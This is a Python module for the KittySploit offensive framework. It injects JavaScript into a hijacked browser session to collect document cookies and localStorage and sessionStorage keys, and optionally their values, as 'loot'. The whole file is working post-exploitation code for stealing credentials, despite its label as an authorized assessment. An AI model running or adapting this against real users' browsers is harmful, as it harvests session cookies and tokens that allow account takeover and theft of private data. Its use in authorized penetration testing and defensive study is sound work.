#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from kittysploit import *
import json

from lib.post.browser.session import BrowserSessionMixin


class Module(Post, BrowserSessionMixin):
    __info__ = {
        "name": "Browser Cookies & Storage Inventory",
        "description": "Enumerate document cookies, localStorage and sessionStorage keys (authorized assessment)",
        "author": "KittySploit Team",
        "session_type": SessionType.BROWSER,
        "tags": ["browser", "cookies", "storage", "gather", "post"],
        "agent": {
            "risk": "intrusive",
            "approval_required": True,
            "produces": ["loot"],
            "chain": {
                "related_modules": [
                    "post/browser/gather/get_cookies",
                    "post/browser/gather/get_session_storage",
                ],
            },
        },
    }

    include_values = OptBool(False, "Include storage values (not only keys)", False)

    def check(self):
        return self.browser_check()

    def run(self):
        with_vals = "true" if bool(self.include_values) else "false"
        js = f"""
        (function() {{
            function dump(store) {{
                if (!store) return {{}};
                const out = {{}};
                for (let i = 0; i < store.length; i++) {{
                    const k = store.key(i);
                    out[k] = {with_vals} ? store.getItem(k) : null;
                }}
                return out;
            }}
            return JSON.stringify({{
                cookies: document.cookie,
                localStorage: dump(window.localStorage),
                sessionStorage: dump(window.sessionStorage),
                indexedDB: !!window.indexedDB
            }});
        }})();
        """
        raw = self.browser_js_eval(js, timeout=15.0)
        if not raw:
            return False
        try:
            data = json.loads(raw) if isinstance(raw, str) else raw
        except json.JSONDecodeError:
            print_info(str(raw)[:6000])
            return True
        print_info("=" * 80)
        print_status("Cookies & web storage")
        print_info(f"  cookies: {str(data.get('cookies', ''))[:1200]}")
        for label in ("localStorage", "sessionStorage"):
            blob = data.get(label) or {}
            print_info(f"  {label} keys: {list(blob.keys())[:40]}")
        print_success("Storage inventory complete")
        return True